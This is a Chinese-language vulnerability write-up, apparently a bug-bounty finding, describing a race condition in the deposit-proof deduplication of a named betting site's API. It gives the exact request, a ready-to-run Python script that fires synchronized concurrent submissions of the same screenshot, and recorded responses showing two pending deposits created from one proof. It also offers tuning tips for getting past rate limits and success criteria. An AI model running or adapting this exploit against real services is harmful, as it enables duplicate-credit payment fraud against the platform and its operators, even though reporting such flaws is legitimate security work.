# crownixbet 入金凭证去重 TOCTOU
## 前置
- 任意已注册用户 Bearer token；一张合法凭证图 proof.png（内容无关，只需 sha256 相同）
- 直连：requests.Session().trust_env=False / curl --noproxy '*'（走平台 mitm 易被限速）

## 请求
POST https://crownixbet.com/api/v1/deposits
multipart/form-data, Authorization: Bearer <TOKEN>
fields: amount=10&method=Venmo&currency=USD&proof_reference=raceTOCTOU10
file:   proof_screenshot=@proof.png (image/png)

201 关键字段：
{"status":"success","message":"Deposit request submitted successfully. Awaiting admin approval.",
 "transaction":{"user_id":<UID>,"type":"deposit","amount":"10.00","credit_amount":"11.50",
  "currency":"USD","status":"pending","method":"Venmo","proof_reference":"raceTOCTOU10",
  "proof_screenshot_url":"deposit_proofs/<随机名>.png","proof_screenshot_hash":"<sha256>","id":<自增>}}

## 并发脚本核心（barrier 同毫秒起跑，每线程独立 Session）
import threading, requests, hashlib
raw = open('proof.png','rb').read()
print('sha256 =', hashlib.sha256(raw).hexdigest())
H = {'User-Agent': UA, 'Accept':'application/json', 'Authorization':'Bearer '+TOKEN}
bar = threading.Barrier(N)
def worker(i):
    s = requests.Session(); s.trust_env = False
    bar.wait()
    r = s.post('https://crownixbet.com/api/v1/deposits', headers=H,
               data={'amount':'10','method':'Venmo','currency':'USD','proof_reference':'raceTOCTOU10'},
               files={'proof_screenshot':('proof.png', raw, 'image/png')}, timeout=30)
    print(i, r.status_code, r.text[:300])
for i in range(N): threading.Thread(target=worker, args=(i,)).start()

## 实测回显（N=10，uid 脱敏）
[00] 201 success amount 10.00 credit_amount 11.50 pending, proof_screenshot_url=<f1>.png
         proof_screenshot_hash=883e2c08b73f681d67a3e1c429af3c78808cc327c64982e33b87cd17aecd6e69, id=178
[01] 201 同上, proof_screenshot_url=<f2>.png, hash 完全相同, id=179
[02]-[07] 429 {"message":"Too Many Attempts."}
[08] 422 {"status":"error","message":"This payment screenshot has already been submitted. If it is still pending, please wait for it to be reviewed."}
[09] 429

=> 同 sha256 落了两笔 pending 入金单（id 178/179，各 credit_amount 11.50）；429 是限速不是查重。

## 对照
- 串行重发同一张图：422 This payment screenshot has already been submitted（非并发时去重有效）
- 同站 daily reward 10 并发：1×200 {"success":true,"amount":1,"new_balance":3,"streak_day":1}
  9×422 Daily reward already claimed => 该接口做了原子占用，证明入金去重是设计缺陷

## 判据 / 失败原因
- 成立：>=2 条 201 且 transaction.id 不同、proof_screenshot_hash 相同
- 只 422：串行或起跑不同步 → 用 Barrier + 每线程独立 Session
- 只 429：并发太大 → 降到 6~10 分批
- 边界：仍需 admin 审批才入账，故 medium